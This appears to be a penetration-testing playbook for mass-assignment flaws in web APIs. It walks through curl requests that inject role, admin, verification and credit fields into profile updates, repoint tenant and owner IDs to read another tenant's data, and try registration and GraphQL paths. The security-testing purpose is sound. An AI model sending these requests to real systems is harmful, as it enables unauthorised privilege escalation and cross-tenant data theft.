> **Purpose:** mass assignment is a server that binds more of your JSON than the form was supposed to send. You add `role`, `is_admin` or `tenant_id` to an otherwise ordinary profile update and the framework writes it to the model. The tell is a response model that exposes fields the UI never shows; the proof is a second read showing the value persisted.

## Detect mass assignment

### Step 01 — Read the model before you write it

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" -H "Cookie: <COOKIE_VALUE>" | jq .
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" -H "Authorization: Bearer <TOKEN>" | jq .
```

**Look for:** fields the form never asked for: `role`, `is_admin`, `isAdmin`, `admin`, `verified`, `email_verified`, `plan`, `tier`, `credits`, `balance`, `permissions`, `org_id`, `tenant_id`, `owner_id`, `account_type`, `approved`, `two_factor_enabled`.
**Decision:** the read model exposes a privileged field → send it on the next write (Step 03). The model is minimal → look for nested objects, bulk endpoints and registration payloads instead.
**Next:** Step 02.
**Common mistake:** trusting the HTML form. The API model is usually wider than the form; `jq 'paths(scalars)'` on a response lists every field name you can try.
**Evidence:** the read response, and the exact field names you intend to write.

### Step 02 — Baseline a legitimate update

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X PATCH "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" \
  -H "Content-Type: application/json" -H "Cookie: <COOKIE_VALUE>" \
  -d '{"display_name":"canary-1337"}' -D /tmp/ma-headers.txt
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" -H "Cookie: <COOKIE_VALUE>" | jq .
```

**Look for:** the successful status code, the response model, and which fields the server echoes back.
**Decision:** the update returns the full model → that is your field map for Step 03. It returns only the changed field → read the model again with Step 01 before probing.
**Next:** Step 03.
**Common mistake:** probing privileged fields before you know a normal write succeeds. If the write path is broken, every probe looks like a rejection.
**Evidence:** the baseline request, the status code and the read-back.

### Step 03 — Add privileged fields

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X PATCH "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" \
  -H "Content-Type: application/json" -H "Cookie: <COOKIE_VALUE>" \
  -d '{"display_name":"canary-1337","role":"admin","is_admin":true,"isAdmin":true,"admin":true,"verified":true,"email_verified":true,"plan":"enterprise","credits":99999}'
```

```bash
# nested and framework-shaped variants when flat keys are stripped
curl -sS -X PATCH "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" \
  -H "Content-Type: application/json" -H "Cookie: <COOKIE_VALUE>" \
  -d '{"user":{"role":"admin","verified":true}}'
curl -sS -X POST "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" \
  -H "Content-Type: application/x-www-form-urlencoded" -H "Cookie: <COOKIE_VALUE>" \
  --data-urlencode "user[role]=admin" --data-urlencode "user[verified]=true"
```

**Look for:** `200`/`204` rather than `422`; a response model that now says `"role":"admin"`; validation errors that name the exact field (`unknown field role` tells you the binding is allow-listed).
**Decision:** the field is echoed or accepted → confirm persistence in Step 04. An unknown-field error → the request object is allow-listed; try the nested shape, a bulk endpoint, or the registration/import path.
**Next:** Step 04.
**Common mistake:** stopping at the response body. Many frameworks filter the response DTO and still persist the extra field.
**Evidence:** the request with the added keys, the status, and the response body.

### Step 04 — Prove the value persisted

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" -H "Cookie: <COOKIE_VALUE>" | jq '.role, .is_admin, .verified, .plan'
curl -sS -i "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" -H "Cookie: <COOKIE_VALUE>" | head -20
```

**Look for:** the privileged value on a fresh read, a new menu item, or an admin-only endpoint that now answers `200` instead of `403`.
**Decision:** the value persisted and an admin action succeeds → full mass-assignment takeover; record the before/after. It persisted but nothing changed → look for the authorisation check that still blocks you (that may be a separate finding).
**Next:** Step 05 if ownership fields exist, otherwise evidence capture.
**Common mistake:** logging out and back in and assuming a fresh session proves persistence. Query the resource itself; do not rely on the UI.
**Evidence:** the read-back with the privileged value, and the admin response.

### Step 05 — Move ownership and tenant keys

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X PATCH "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" \
  -H "Content-Type: application/json" -H "Cookie: <COOKIE_VALUE>" \
  -d '{"org_id":"<TARGET_ACCOUNT>","tenant_id":"<TARGET_ACCOUNT>","owner_id":"<TARGET_ACCOUNT>"}'
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" -H "Cookie: <COOKIE_VALUE>" | jq .
```

**Look for:** a write that repoints your object at another tenant, or a read after the write that returns someone else's data.
**Decision:** the object moved and you can read the other tenant's data → cross-tenant mass assignment; that is a high-impact finding on its own. The write is rejected → ownership keys are protected; keep the privilege result from Step 04.
**Next:** evidence capture.
**Common mistake:** changing `tenant_id` on your own profile and calling it IDOR without reading the other tenant's object. The impact is the cross-tenant read, not the field write.
**Evidence:** the write, the read, and proof the data belongs to another account.

### Step 06 — Try the other binding surfaces

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" \
  -H "Content-Type: application/json" \
  -d '{"email":"canary@example.com","password":"<PASSWORD>","role":"admin","verified":true}'
curl -sS -X POST "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" \
  -H "Content-Type: application/json" -H "Cookie: <COOKIE_VALUE>" \
  -d '{"mutation":"mutation { updateUser(input:{id:\"<RID>\", role: ADMIN}) { id role } }"}'
```

**Look for:** registration, invite, import, bulk-update and GraphQL mutations that bind input to the same model but skip the profile-path allow-list.
**Decision:** one of these accepts the key → that is the bypass for an allow-listed profile endpoint; document the exact surface. None accept it → the model is consistently protected on every write path you can reach.
**Next:** evidence capture.
**Common mistake:** testing only `PATCH /profile`. Registration and bulk endpoints frequently share the model but not the validation.
**Evidence:** the surface, the request, and the persisted value.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Read model exposes `role` | Write it (Step 03) | Assume the write path allows it |
| `422` names the field as unknown | Try nested/bulk/registration (Step 06) | Repeat the same flat body |
| Response filters the field | Read it back (Step 04) | Conclude it was dropped |
| Admin endpoint now answers | Prove an admin action (Step 04) | Stop at the field value |
| `tenant_id` writable | Cross-tenant read (Step 05) | Report only the write |
| Nothing persists | Model is allow-listed | Report a theoretical issue |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `422 unknown field` | Allow-list on the input DTO | Use the nested or bulk surface (Step 06) |
| `200` but value unchanged | Response DTO filters output | Read the resource directly |
| Field rejected only for non-admins | Field-level authorisation | Try the registration path or a different role |
| Works in the UI, not in curl | CSRF token missing | Copy the token and cookie from the working request |
| GraphQL rejects the field | Input type is explicit | Enumerate the input type; do not guess field names |
| Value resets at next login | Derived from an external IdP | Check the identity source; the app may sync it back |

## Evidence

- The read model showing the privileged field.
- The baseline write and the privileged write, with status codes.
- The second read proving the value persisted.
- The admin action or cross-tenant read that the value unlocked.
- The exact binding surface (profile, registration, bulk or GraphQL).

## References

- OWASP mass assignment: <https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html>
- PortSwigger API testing — mass assignment: <https://portswigger.net/web-security/api-testing>
- `man curl`, `jq --help`.

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `curl` and `jq`. No target was contacted, so every step is **Documented**. Binding behaviour depends on the framework (strong parameters, serializers, DTOs, input types); Steps 05–06 are **Conditional** and only run on an authorised lab.
